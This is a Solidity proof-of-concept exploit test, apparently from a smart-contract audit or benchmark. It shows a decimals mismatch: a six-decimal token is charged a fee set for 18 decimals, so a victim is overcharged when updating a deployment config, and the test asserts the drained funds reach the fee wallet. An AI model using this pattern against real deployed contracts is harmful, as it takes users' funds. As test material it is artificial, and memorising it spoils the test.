// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract SixDecimalsToken_9113_L03_r2 is MockERC20 {
    function decimals() public pure returns (uint8) {
        return 6;
    }
}

contract Exploit_9113_L03_r2 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xB0B);
        SixDecimalsToken_9113_L03_r2 token = new SixDecimalsToken_9113_L03_r2();

        _victim(victim);
        _attacker(victim);
        _protocol(address(blueprint));
        _measureToken(address(token));

        _impact("token_decimals", 18);
        _impact("token_decimals_actual", 6);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_extra_approval", 1);

        _setup(token);

        token.mint(victim, 1e18);
        vm.prank(victim);
        token.approve(address(blueprint), 1e18);

        (bytes32 projectId, bytes32 requestID) = _create(victim, address(token));

        vm.prank(address(0xBEEF));
        blueprint.submitDeploymentRequest(projectId, requestID);

        uint256 beforeBal = token.balanceOf(victim);
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfig(address(token), projectId, requestID, "updated");
        uint256 afterBal = token.balanceOf(victim);

        assertEq(beforeBal - afterBal, 1e18, "overcharged");
        assertEq(token.balanceOf(blueprint.feeCollectionWalletAddress()), 1e18, "fee");
    }

    function _setup(SixDecimalsToken_9113_L03_r2 token) private {
        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(token), 1e18);
    }

    function _create(address victim, address token) private returns (bytes32 projectId, bytes32 requestID) {
        projectId = keccak256(abi.encodePacked("proj", victim));
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(projectId, "proposal", address(0), "server", token);
    }
}
